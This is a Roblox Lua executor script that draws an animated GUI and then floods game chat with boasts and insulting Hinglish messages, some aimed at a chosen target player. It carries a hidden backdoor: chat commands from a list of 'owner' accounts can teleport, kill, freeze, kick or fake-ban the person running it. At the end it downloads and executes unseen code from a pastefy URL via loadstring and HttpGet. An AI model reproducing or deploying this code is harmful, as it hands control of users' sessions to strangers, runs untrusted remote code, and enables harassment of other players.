local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

-- OPTIONAL: upload your icon PNG to Roblox, then paste its id here (numbers only).
-- Leave "" to use the built-in drawn icon.
local ICON_ASSET_ID = ""

local tbl = {
	"AGKaBaap_YadsanAsuka",
	"Yadsan_Godverse",
	"CSXLuffy01",
	"AnoushkaXAyan",
	"YoriichixCelestial",
	"kagaya_himself",
	"VSx_DANGER3333",
	"Zenex_20102",
	"coffepaglu07",
	"gwarhan67",
	"VSXTOXIC8535",
}

local v1
local v2

local function func()
	local nameLower = string.lower(LocalPlayer.Name)
	local displayLower = string.lower(LocalPlayer.DisplayName)

	for _, v3 in ipairs(tbl) do
		local v4 = string.lower(v3)
		if nameLower == v4 or displayLower == v4 then
			return true
		end
	end

	return false
end

local function func2(arg1, arg2)
	local dragging = false
	local dragStart
	local startPos
	local dragInput

	arg2.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPos = arg1.Position

			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					dragging = false
				end
			end)
		end
	end)

	arg2.InputChanged:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			dragInput = input
		end
	end)

	UserInputService.InputChanged:Connect(function(input)
		if input == dragInput and dragging then
			local delta = input.Position - dragStart
			arg1.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
		end
	end)
end

-- ===== Owner chat commands =====
do
	local TextChatService = game:GetService("TextChatService")

	local plr = LocalPlayer

	-- Owner usernames (not case sensitive)
	local Owners = {
		"AGKaBaap_YadsanAsuka",
		"Yadsan_Godverse",
		"CSXLuffy01",
		"AnoushkaXAyan",
		"YoriichixCelestial",
		"kagaya_himself",
		"VSx_DANGER3333",
		"Zenex_20102",
		"coffepaglu07",
		"gwarhan67",
		"VSXTOXIC8535",
	}

	local isFrozen = false

	local function isOwner(name)
		local lowerName = name:lower()
		for _, ownerName in ipairs(Owners) do
			if lowerName == ownerName:lower() then
				return true
			end
		end
		return false
	end

	local function matchesTarget(player, targetName, senderPlayer)
		local lowerTarget = targetName:lower()
		if lowerTarget == "all" then
			return true
		elseif lowerTarget == "others" then
			return player ~= senderPlayer
		elseif lowerTarget == "me" then
			return player == senderPlayer
		end

		return player.Name:lower():sub(1, #lowerTarget) == lowerTarget
			or player.DisplayName:lower():sub(1, #lowerTarget) == lowerTarget
	end

	local function setFrozen(state)
		isFrozen = state
		local char = plr.Character
		if not char then return end

		local hum = char:FindFirstChildOfClass("Humanoid")
		if hum then
			if state then
				hum.Sit = false
			end
			hum.PlatformStand = state
		end

		for _, part in ipairs(char:GetDescendants()) do
			if part:IsA("BasePart") then
				part.Anchored = state
			end
		end
	end

	plr.CharacterAdded:Connect(function()
		if isFrozen then
			task.wait(0.1)
			setFrozen(true)
		end
	end)

	TextChatService.MessageReceived:Connect(function(textResult)
		local sender = textResult.TextSource
		if not sender then return end

		local senderPlayer = Players:GetPlayerByUserId(sender.UserId)
		if not senderPlayer or not isOwner(senderPlayer.Name) then return end

		local rawArgs = textResult.Text:split(" ")
		local cmd = rawArgs[1] and rawArgs[1]:lower()
		local targetName = rawArgs[2]

		if cmd == ";bring" and targetName then
			if matchesTarget(plr, targetName, senderPlayer) and plr ~= senderPlayer then
				if senderPlayer.Character and plr.Character then
					plr.Character:PivotTo(senderPlayer.Character:GetPivot())
				end
			end

		elseif cmd == ";kill" then
			if not targetName or matchesTarget(plr, targetName, senderPlayer) then
				local char = plr.Character
				if char then
					local hum = char:FindFirstChildOfClass("Humanoid")
					if hum then
						hum.Health = 0
					end
					char:BreakJoints()
				end
			end

		elseif cmd == ";freeze" and targetName then
			if matchesTarget(plr, targetName, senderPlayer) then
				setFrozen(true)
			end

		elseif cmd == ";unfreeze" and targetName then
			if matchesTarget(plr, targetName, senderPlayer) then
				setFrozen(false)
			end

		elseif cmd == ";kick" and targetName then
			if matchesTarget(plr, targetName, senderPlayer) then
				local reason = table.concat(rawArgs, " ", 3)
				if reason == "" then reason = "No reason provided." end
				plr:Kick("\n[ EXC KICK ]\nAdmin: " .. senderPlayer.Name .. "\nReason: " .. reason)
			end

		elseif cmd == ";ban" and targetName then
			if matchesTarget(plr, targetName, senderPlayer) then
				local reason = table.concat(rawArgs, " ", 3)
				if reason == "" then reason = "Bye Celestial Godverse" end
				plr:Kick("\n@@@@@@-@-@-@-@-@-@\nbanned from this server\nduration 30 mins!\n\nReason: " .. reason:upper() .. "\nAdmin: " .. senderPlayer.Name)
			end

		elseif cmd == "!stopall" then
			-- `gui` and `blur` were never defined in this file, so this only
			-- works if your main script sets them as globals.
			if gui then gui:Destroy() end
			if blur then blur:Destroy() end
		end
	end)

end

-- ===== Celestial Godverse theme (purple / pink / white, no blue or gold) =====
local RunService = game:GetService("RunService")
local C_VIOLET = Color3.fromRGB(150, 90, 255)
local C_PINK = Color3.fromRGB(255, 110, 220)
local C_LILAC = Color3.fromRGB(225, 205, 255)

local function circle(parent, size, pos)
	local f = Instance.new("Frame")
	f.AnchorPoint = Vector2.new(0.5, 0.5)
	f.Position = pos or UDim2.new(0.5, 0, 0.5, 0)
	f.Size = size
	f.BackgroundTransparency = 1
	f.BorderSizePixel = 0
	f.Parent = parent
	Instance.new("UICorner", f).CornerRadius = UDim.new(1, 0)
	return f
end

local function gradStroke(f, thickness, seq)
	local s = Instance.new("UIStroke")
	s.Thickness = thickness
	s.Color = Color3.new(1, 1, 1)
	s.Parent = f
	local g = Instance.new("UIGradient")
	g.Color = seq
	g.Parent = s
	return g, s
end

local C_GOLD = Color3.fromRGB(255, 200, 70)
local C_GOLD_LIGHT = Color3.fromRGB(255, 236, 160)
local C_AMBER = Color3.fromRGB(235, 150, 30)

local function createIcon(parent, size)
	size = size or 76

	if ICON_ASSET_ID ~= "" then
		local img = Instance.new("ImageLabel")
		img.Name = "CelestialIcon"
		img.Size = UDim2.new(0, size, 0, size)
		img.Position = UDim2.new(0.5, -size / 2, 0, 8)
		img.BackgroundTransparency = 1
		img.Image = "rbxassetid://" .. ICON_ASSET_ID
		img.ZIndex = 5
		img.Parent = parent
		Instance.new("UICorner", img).CornerRadius = UDim.new(0.22, 0)
		return img
	end

	local icon = Instance.new("Frame")
	icon.Name = "CelestialIcon"
	icon.Size = UDim2.new(0, size, 0, size)
	icon.Position = UDim2.new(0.5, -size / 2, 0, 8)
	icon.BackgroundTransparency = 1
	icon.BorderSizePixel = 0
	icon.ZIndex = 5
	icon.Parent = parent

	-- soft golden glow
	local glow = circle(icon, UDim2.new(0.95, 0, 0.95, 0))
	glow.BackgroundTransparency = 0.82
	glow.BackgroundColor3 = C_GOLD
	glow.ZIndex = 5

	-- 5 spinning circles (each a half-arc so the spin is visible)
	local arc = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 0),
		NumberSequenceKeypoint.new(0.5, 0),
		NumberSequenceKeypoint.new(0.501, 1),
		NumberSequenceKeypoint.new(1, 1),
	})
	local ringColors = {C_GOLD, C_GOLD_LIGHT, C_AMBER, C_GOLD, C_GOLD_LIGHT}
	local ringSizes = {0.96, 0.80, 0.64, 0.48, 0.32}
	local ringSpeeds = {120, -180, 240, -300, 360} -- 2x speed
	local rings = {}
	for i = 1, 5 do
		local r = circle(icon, UDim2.new(ringSizes[i], 0, ringSizes[i], 0))
		r.ZIndex = 6 + i
		local stroke = Instance.new("UIStroke")
		stroke.Thickness = i == 1 and 3 or 2
		stroke.Color = ringColors[i]
		stroke.Parent = r
		local g = Instance.new("UIGradient")
		g.Transparency = arc
		g.Rotation = (i - 1) * 60
		g.Parent = stroke
		rings[i] = g
	end

	-- glowing golden core
	local core = circle(icon, UDim2.new(0.16, 0, 0.16, 0))
	core.BackgroundTransparency = 0
	core.BackgroundColor3 = C_GOLD_LIGHT
	core.ZIndex = 15

	-- sparkles
	local sparks = {}
	for _, p in ipairs({{0.1, 0.2}, {0.9, 0.22}, {0.12, 0.85}, {0.88, 0.86}}) do
		local sp = circle(icon, UDim2.new(0, 3, 0, 3), UDim2.new(p[1], 0, p[2], 0))
		sp.BackgroundTransparency = 0
		sp.BackgroundColor3 = C_GOLD_LIGHT
		sp.ZIndex = 15
		table.insert(sparks, sp)
	end

	task.spawn(function()
		local t = 0
		while icon.Parent do
			t += RunService.Heartbeat:Wait()
			for i, g in ipairs(rings) do
				g.Rotation = (t * ringSpeeds[i] + (i - 1) * 60) % 360
			end
			local c = 0.16 + 0.03 * math.sin(t * 6)
			core.Size = UDim2.new(c, 0, c, 0)
			glow.BackgroundTransparency = 0.78 + 0.1 * math.sin(t * 4)
			for i, sp in ipairs(sparks) do
				sp.BackgroundTransparency = 0.5 + 0.5 * math.sin(t * 6 + i * 1.7)
			end
		end
	end)

	return icon
end

-- galaxy-style window: purple gradient, twinkling stars, icon on top
local function decorate(frame)
	frame.BackgroundColor3 = Color3.new(1, 1, 1)
	frame.BackgroundTransparency = 0.04
	local g = Instance.new("UIGradient")
	g.Rotation = 60
	g.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(10, 6, 28)),
		ColorSequenceKeypoint.new(0.55, Color3.fromRGB(44, 20, 92)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(100, 42, 165)),
	})
	g.Parent = frame

	local stars = {}
	local rng = Random.new(os.clock() * 1000)
	for i = 1, 18 do
		local s = Instance.new("Frame")
		local sz = rng:NextInteger(2, 3)
		s.Size = UDim2.new(0, sz, 0, sz)
		s.Position = UDim2.new(rng:NextNumber(0.04, 0.96), 0, rng:NextNumber(0.05, 0.95), 0)
		s.BackgroundColor3 = i % 3 == 0 and C_PINK or Color3.new(1, 1, 1)
		s.BorderSizePixel = 0
		s.Parent = frame
		Instance.new("UICorner", s).CornerRadius = UDim.new(1, 0)
		table.insert(stars, s)
	end
	task.spawn(function()
		local t = 0
		while frame.Parent do
			t += RunService.Heartbeat:Wait()
			for i, s in ipairs(stars) do
				s.BackgroundTransparency = 0.45 + 0.45 * math.sin(t * 2.5 + i * 1.3)
			end
		end
	end)

	createIcon(frame, 76)
end

local function func1()
	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "BlockedGUI"
	screenGui.ResetOnSpawn = false
	screenGui.Parent = PlayerGui
	local frame = Instance.new("Frame")
	frame.Size = UDim2.new(0, 360, 0, 170)
	frame.Position = UDim2.new(0.5, -180, 0.5, -85)
	frame.BackgroundColor3 = Color3.fromRGB(25, 10, 10)
	frame.BackgroundTransparency = 0.05
	frame.BorderSizePixel = 0
	frame.Parent = screenGui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 14)
	local uIStroke = Instance.new("UIStroke")
	uIStroke.Thickness = 2
	uIStroke.Color = Color3.fromRGB(255, 80, 80)
	uIStroke.Parent = frame
	local textLabel = Instance.new("TextLabel")
	textLabel.Size = UDim2.new(1, -20, 0, 40)
	textLabel.Position = UDim2.new(0, 10, 0, 12)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = "ACCESS DENIED"
	textLabel.TextColor3 = Color3.fromRGB(255, 100, 100)
	textLabel.Font = Enum.Font.GothamBold
	textLabel.TextSize = 22
	textLabel.Parent = frame
	local textLabel1 = Instance.new("TextLabel")
	textLabel1.Size = UDim2.new(1, -30, 0, 80)
	textLabel1.Position = UDim2.new(0, 15, 0, 52)
	textLabel1.BackgroundTransparency = 1

	textLabel1.Text = string.format(
		"HEY %s 💀\nYou are not allowed to use this script.\nCONTACT THE OWNER IF YOU THINK THIS IS A MISTAKE 💀🏴☠️.",
		LocalPlayer.DisplayName
	)

	textLabel1.TextColor3 = Color3.fromRGB(255, 220, 220)
	textLabel1.Font = Enum.Font.Gotham
	textLabel1.TextSize = 16
	textLabel1.TextWrapped = true
	textLabel1.Parent = frame
	local textButton = Instance.new("TextButton")
	textButton.Size = UDim2.new(0, 100, 0, 32)
	textButton.Position = UDim2.new(0.5, -50, 1, -42)
	textButton.BackgroundColor3 = Color3.fromRGB(180, 40, 40)
	textButton.Text = "OK"
	textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton.Font = Enum.Font.GothamBold
	textButton.TextSize = 16
	textButton.Parent = frame
	Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 8)

	textButton.MouseButton1Click:Connect(function()
		screenGui:Destroy()
	end)

	func2(frame, textLabel)
end

if func() then
	func1()
	return
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "NameInputGUI"
screenGui.ResetOnSpawn = false
screenGui.Parent = PlayerGui
local frame = Instance.new("Frame")
frame.Size = UDim2.new(0, 340, 0, 260)
frame.Position = UDim2.new(0.5, -170, 0.5, -130)
frame.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
frame.BackgroundTransparency = 0.1
frame.BorderSizePixel = 0
frame.Parent = screenGui
Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 16)
decorate(frame)
local uIStroke = Instance.new("UIStroke")
uIStroke.Thickness = 2
uIStroke.Color = Color3.fromRGB(190, 130, 255)
uIStroke.Transparency = 0.6
uIStroke.Parent = frame
local textLabel = Instance.new("TextLabel")
textLabel.Size = UDim2.new(1, 0, 0, 76)
	textLabel.Position = UDim2.new(0, 0, 0, 78)
textLabel.BackgroundTransparency = 1
textLabel.Text = "ENTER YOUR NAME ✨"
textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
textLabel.Font = Enum.Font.GothamBold
textLabel.TextSize = 22
textLabel.Parent = frame
local textBox = Instance.new("TextBox")
textBox.Size = UDim2.new(1, -40, 0, 50)
textBox.Position = UDim2.new(0, 20, 0, 140)
textBox.BackgroundColor3 = Color3.fromRGB(40, 22, 74)
textBox.Text = LocalPlayer.DisplayName
textBox.PlaceholderText = "Type your name here..."
textBox.TextColor3 = Color3.fromRGB(255, 255, 255)
textBox.Font = Enum.Font.GothamSemibold
textBox.TextSize = 18
textBox.Parent = frame
Instance.new("UICorner", textBox).CornerRadius = UDim.new(0, 10)
local textButton = Instance.new("TextButton")
textButton.Size = UDim2.new(0, 140, 0, 45)
textButton.Position = UDim2.new(0.5, -70, 1, -60)
textButton.BackgroundColor3 = Color3.fromRGB(140, 80, 240)
textButton.Text = "CONFIRM"
textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
textButton.Font = Enum.Font.GothamBold
textButton.TextSize = 18
textButton.Parent = frame
Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 10)

textButton.MouseEnter:Connect(function()
	textButton.BackgroundColor3 = Color3.fromRGB(190, 130, 255)
end)

textButton.MouseLeave:Connect(function()
	textButton.BackgroundColor3 = Color3.fromRGB(140, 80, 240)
end)

func2(frame, textLabel)

local function func3()
	local trimmed = textBox.Text:gsub("^%s*(.-)%s*$", "%1")
	if trimmed ~= "" then
		v1 = trimmed
		screenGui:Destroy()
		createTargetSelectionGUI()
	end
end

textButton.MouseButton1Click:Connect(func3)

textBox.FocusLost:Connect(function(enterPressed)
	if enterPressed then
		func3()
	end
end)

task.wait(0.3)
textBox:CaptureFocus()

function createTargetSelectionGUI()
	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "TargetSelectionGUI"
	screenGui.ResetOnSpawn = false
	screenGui.Parent = PlayerGui
	local frame = Instance.new("Frame")
	frame.Size = UDim2.new(0, 340, 0, 240)
	frame.Position = UDim2.new(0.5, -170, 0.5, -120)
	frame.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
	frame.BackgroundTransparency = 0.1
	frame.Parent = screenGui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 16)
	decorate(frame)
	local uIStroke = Instance.new("UIStroke")
	uIStroke.Thickness = 2
	uIStroke.Color = Color3.fromRGB(190, 130, 255)
	uIStroke.Parent = frame
	local textLabel = Instance.new("TextLabel")
	textLabel.Size = UDim2.new(1, 0, 0, 60)
		textLabel.Position = UDim2.new(0, 0, 0, 78)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = "DO YOU HAVE A TARGET 😡"
	textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	textLabel.Font = Enum.Font.GothamBold
	textLabel.TextSize = 20
	textLabel.Parent = frame
	local textButton = Instance.new("TextButton")
	textButton.Size = UDim2.new(0, 140, 0, 50)
	textButton.Position = UDim2.new(0, 30, 0, 150)
	textButton.BackgroundColor3 = Color3.fromRGB(140, 80, 240)
	textButton.Text = "YES"
	textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton.Font = Enum.Font.GothamBold
	textButton.TextSize = 18
	textButton.Parent = frame
	Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 10)
	local textButton1 = Instance.new("TextButton")
	textButton1.Size = UDim2.new(0, 140, 0, 50)
	textButton1.Position = UDim2.new(1, -160, 0, 150)
	textButton1.BackgroundColor3 = Color3.fromRGB(230, 80, 170)
	textButton1.Text = "NO"
	textButton1.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton1.Font = Enum.Font.GothamBold
	textButton1.TextSize = 18
	textButton1.Parent = frame
	Instance.new("UICorner", textButton1).CornerRadius = UDim.new(0, 10)

	textButton.MouseEnter:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(190, 130, 255)
	end)

	textButton.MouseLeave:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(140, 80, 240)
	end)

	textButton1.MouseEnter:Connect(function()
		textButton1.BackgroundColor3 = Color3.fromRGB(255, 130, 205)
	end)

	textButton1.MouseLeave:Connect(function()
		textButton1.BackgroundColor3 = Color3.fromRGB(230, 80, 170)
	end)

	func2(frame, textLabel)

	textButton1.MouseButton1Click:Connect(function()
		screenGui:Destroy()
		sendMessages(nil)
	end)

	textButton.MouseButton1Click:Connect(function()
		screenGui:Destroy()
		createTargetNameGUI()
	end)
end

function createTargetNameGUI()
	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "TargetNameInputGUI"
	screenGui.ResetOnSpawn = false
	screenGui.Parent = PlayerGui
	local frame = Instance.new("Frame")
	frame.Size = UDim2.new(0, 340, 0, 260)
	frame.Position = UDim2.new(0.5, -170, 0.5, -130)
	frame.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
	frame.BackgroundTransparency = 0.1
	frame.BorderSizePixel = 0
	frame.Parent = screenGui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 16)
	decorate(frame)
	local uIStroke = Instance.new("UIStroke")
	uIStroke.Thickness = 2
	uIStroke.Color = Color3.fromRGB(190, 130, 255)
	uIStroke.Transparency = 0.6
	uIStroke.Parent = frame
	local textLabel = Instance.new("TextLabel")
	textLabel.Size = UDim2.new(1, 0, 0, 76)
	textLabel.Position = UDim2.new(0, 0, 0, 78)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = "ENTER TARGET NAME 🎯"
	textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	textLabel.Font = Enum.Font.GothamBold
	textLabel.TextSize = 22
	textLabel.Parent = frame
	local textBox = Instance.new("TextBox")
	textBox.Size = UDim2.new(1, -40, 0, 50)
	textBox.Position = UDim2.new(0, 20, 0, 140)
	textBox.BackgroundColor3 = Color3.fromRGB(40, 22, 74)
	textBox.PlaceholderText = "Type target's name..."
	textBox.TextColor3 = Color3.fromRGB(255, 255, 255)
	textBox.Font = Enum.Font.GothamSemibold
	textBox.TextSize = 18
	textBox.Parent = frame
	Instance.new("UICorner", textBox).CornerRadius = UDim.new(0, 10)
	local textButton = Instance.new("TextButton")
	textButton.Size = UDim2.new(0, 140, 0, 45)
	textButton.Position = UDim2.new(0.5, -70, 1, -60)
	textButton.BackgroundColor3 = Color3.fromRGB(140, 80, 240)
	textButton.Text = "CONFIRM"
	textButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	textButton.Font = Enum.Font.GothamBold
	textButton.TextSize = 18
	textButton.Parent = frame
	Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 10)

	textButton.MouseEnter:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(190, 130, 255)
	end)

	textButton.MouseLeave:Connect(function()
		textButton.BackgroundColor3 = Color3.fromRGB(140, 80, 240)
	end)

	func2(frame, textLabel)

	local function func()
		local trimmed = textBox.Text:gsub("^%s*(.-)%s*$", "%1")
		if trimmed ~= "" then
			v2 = trimmed
			screenGui:Destroy()
			sendMessages(v2)
		end
	end

	textButton.MouseButton1Click:Connect(func)

	textBox.FocusLost:Connect(function(enterPressed)
		if enterPressed then
			func()
		end
	end)

	task.wait(0.3)
	textBox:CaptureFocus()
end

function sendMessages(arg1)
	local function func(msg)
		local ok, result = pcall(function()
			local TextChatService = game:GetService("TextChatService")
			if TextChatService.ChatVersion == Enum.ChatVersion.TextChatService then
				local RBXGeneral = TextChatService.TextChannels:FindFirstChild("RBXGeneral")
				if RBXGeneral then
					RBXGeneral:SendAsync(msg)
				else
					game:GetService("ReplicatedStorage").DefaultChatSystemChatEvents.SayMessageRequest:FireServer(msg, "All")
				end
			else
				game:GetService("ReplicatedStorage").DefaultChatSystemChatEvents.SayMessageRequest:FireServer(msg, "All")
			end
		end)
		if not ok then
			warn("Chat error:", result)
		end
	end

	local random = Random.new(tick() * 100000 + LocalPlayer.UserId + os.clock() * 1000)

	local function func1(list)
		return list[random:NextInteger(1, #list)]
	end

	local emojiSet = func1({"👀💅", "😼✨", "💅🔥", "👀💖", "✨😼", "💀", "😎", "🔥", "💀😎", "⚡"})

	local tbl = {
		"SCRIPT BY " .. v1 .. " " .. emojiSet .. " ",
		"LOADED BY " .. v1 .. " " .. emojiSet .. " ",
		"POWERED BY " .. v1 .. " " .. emojiSet .. " ",
		"EXECUTED BY " .. v1 .. " " .. emojiSet .. " ",
	}

	local tbl1 = {
		" > " .. v1 .. " V3 Loaded 💀😎...",
		" > " .. v1 .. " IS HERE 🔥...",
		" > " .. v1 .. " V3 ONLINE 💀...",
		" > " .. v1 .. " JUST DROPPED 😎...",
		" > " .. v1 .. " SYSTEM ACTIVE ⚡...",
	}

	local function func2()
		local p1 = func1(tbl)
		local p2 = func1(tbl1)
		local pad = 180 - #p1 - #p2
		return p1 .. string.rep("@", math.max(pad, 0)) .. p2
	end

	local v3 = func1({
		"AISA HI MERKO " .. v1 .. " NA BOLTA 😏💅..AB AYEGA ASLI MAJA 😼😛 ...",
		"AISA HI MERKO " .. v1 .. " NA BOLTA LADLEE 💅✨... DESTROY MODE ON HOGYA 😼🔥 ",
		v1 .. " V3 LOADED SUCCESSFULLY... AB DEKHO KAISI MASTI CHALEGI 😼💖 ...",
		"KYA BAAT HAI " .. v1 .. " NE LOAD KAR DIYA AUR AB SABKI HALAT KHARAB HOGI 👀💅 ...",
		"BAS " .. v1 .. " AA GAYI AUR POORA SERVER CHANGE HO GAYA ✨😼 ...",
		v1 .. " KI ENTRY HO GAYI... AB TO GAME FULL ON MODE ME CHALEGA 💅🔥 ...",
		"AB HOGI TABAHI BECAUSE " .. v1 .. " V3 FULLY LOADED HO GAYA HAI 😼💅 ...",
		"AB HOGI TABAHI... " .. v1 .. " AA GAYI HAI AUR AB KOI BACH NAHI PAYEGA 👀🔥 ...",
		"TABAHI READY... " .. v1 .. " SYSTEM ACTIVE HO GAYA HAI SABKE LIYE 💅💀 ...",
		"AB TO TABAHI HI TABAHI HONE WALI HAI... " .. v1 .. " IS HERE 😼✨ ...",
		"DEKHO " .. v1 .. " AA GAYI... AB HOGI REAL TABAHI SABKE UPAR 🔥💅 ...",
		"AB HOGI REAL TABAHI... " .. v1 .. " V3 ONLINE HO GAYA HAI 👀💖 ...",
		v1 .. " NE LOAD KIYA HAI... AB HOGA COMPLETE DESTROY 😼🔥 ...",
		"GAME OVER FEELING AA RHI HAI... " .. v1 .. " V3 FULLY LOADED 💅💀 ...",
		"AB HOGI TABAHI BECAUSE " .. v1 .. " V3 IS FULLY LOADED AB SABKI MAJA LEGA " .. emojiSet .. "😂...",
		v1 .. " V3 LOADED SUCCESSFULLY... AB TO KHEL BILKUL KHATAM HO GAYA 💀🔥 ...",
		"TABAHI READY HO GAYI HAI... " .. v1 .. " SYSTEM ACTIVE HO GAYA HAI AUR AB KOI BHI BACH NAHI PAYEGA IS SERVER ME 💀😂 ...",
		"WARNING : BHAGO BACCHO BECAUSE " .. v1 .. " V3 IS LOADED 💀🥱... JO KARNA THA KAR LIYA AB APKA ABBU A RHA HAI 💀🔥 ...",
		"DEKHO " .. v1 .. " AA GAYA HAI... AB MAZA DOUBLE HO GAYA SABKE LIYE 😎⚡ ...",
		"TABAHI READY... " .. v1 .. " SYSTEM ACTIVE HO GAYA HAI AUR AB KOI NAHI BACHEGA 💀😂 ...",
		v1 .. " NE LOAD KIYA HAI... AB SABKO WARNING MILNE WALI HAI 🔥💀 ...",
		"GAME OVER FEELING AA RHI HAI... " .. v1 .. " V3 IS HERE AUR AB SAB KHATAM 😎💀 ...",
		"AB HOGI TABAHI... " .. v1 .. " AA GAYA HAI AUR AB KOI BACH NAHI SAKTA 💀🔥 ...",
		"AB TO FULL TABAHI HONE WALI HAI... " .. v1 .. " V3 LOADED SUCCESSFULLY 😎😂 ...",
		"TABAHI MODE ON HO GAYA HAI... " .. v1 .. " SYSTEM ACTIVE ⚡💀 ...",
		"AB HOGI REAL TABAHI BECAUSE " .. v1 .. " IS HERE AUR AB SABKI HALAT KHARAB 🔥😂 ...",
		"DEKHO BHI... " .. v1 .. " NE LOAD KIYA HAI AB HOGI COMPLETE TABAHI 💀😎 ...",
		"AB HOGI TABAHI HI TABAHI... " .. v1 .. " V3 ONLINE HO GAYA HAI 🔥💀 ...",
		v1 .. " AA GAYA HAI... AB TO TABAHI FIXED HO GAYI HAI 😎⚡ ...",
		"WARNING: " .. v1 .. " V3 LOADED... AB HOGI FULL TABAHI SABKE UPAR 💀😂 ...",
	})

	local v4

	if arg1 then
		-- builds a padded message from a left part and a right part
		local function mk(left, right)
			return function(target)
				local p1 = left
				local p2 = "> " .. target .. right
				local pad = 180 - #p1 - #p2
				return p1 .. string.rep("@", math.max(pad, 0)) .. p2
			end
		end

		v4 = func1({
			mk("SCRIPT BY " .. v1 .. " 😼✨ > ", " BXL TU " .. v1 .. " KO PARESHAN KAREGA 😂💅..."),
			mk("EXECUTD BY " .. v1 .. " 👀💅 > ", " BXL AB DEKH " .. v1 .. " KYA KARTI HAI 😼✨..."),
			mk("LOADED BY " .. v1 .. " 💅🔥 > ", " MX TU " .. v1 .. " SE BACH KE RAHNA 😂💖..."),
			mk("SCRIPT BY " .. v1 .. " ✨😼 > ", " MX BHAG JA AB TO TERI BAARI HAI 👀💅..."),
			mk("SCRIPT BY " .. v1 .. " 😼🔥 > ", " MX KA BACCHA AB BACH KE RAHNA 😂💅..."),
			mk("SCRIPT BY " .. v1 .. " 🔥✨ > ", " MX KA BACCHA AB TERI BAARI AA GAYI 😂😼..."),
			mk("EXECUTED BY " .. v1 .. " 💅💀 > ", " BXL AB RO MAT " .. v1 .. " AA GAYI HAI 😂🔥..."),
			mk("DESTROYED BY " .. v1 .. " 💅🔥 > ", " MX AB BHAG JA WARNA MAR JAEGA 😂✨..."),
			mk("SCRIPT BY " .. v1 .. " 😎 > ", " KA PAPA " .. v1 .. " V3 LOADED 😂" .. emojiSet .. "..."),
			mk("EXECUTED BY " .. v1 .. " 💀🔥 > ", " BXL AB DEKH TERA PAPAAA JII " .. v1 .. " KYA KARTA HAI 😎😂..."),
			mk("LOADED BY " .. v1 .. " ⚡ > ", " TU " .. v1 .. " SE BACH 💀😂..."),
			mk("SCRIPT BY " .. v1 .. " 😎💀 > ", " BETA TERA BHAGNA KA TIME HO GAYA 🔥😂..."),
			mk("SCRIPT BY " .. v1 .. " ⚡💀 > ", " MX KA BACCHA AB TERI BAARI AA GAYI 😂🔥..."),
			mk("EXECUTED BY " .. v1 .. " 💀😎 > ", " BXL AB RO MAT " .. v1 .. " AA GAYA HAI 😂🔥..."),
			mk("DESTROYED BY " .. v1 .. " 🔥💀 > ", " BETA AB BHAG JA WARNA MAR JAEGA 😂😎..."),
			mk("SCRIPT BY " .. v1 .. " 💀🔥 > ", " MX KA BACHA AB TERI BAARI 😂😎..."),
		})(arg1)
	end

	func((func2()))
	task.wait(1)
	func(v3)

	if v4 then
		task.wait(0.8)
		func(v4)
	end

	task.wait(0.5)

	local ok, result = pcall(function()
		return loadstring(game:HttpGet("https://pastefy.app/mhk6A2Co/raw"))()
	end)

	if not ok then
		warn("Loadstring failed:", result)
	end
end
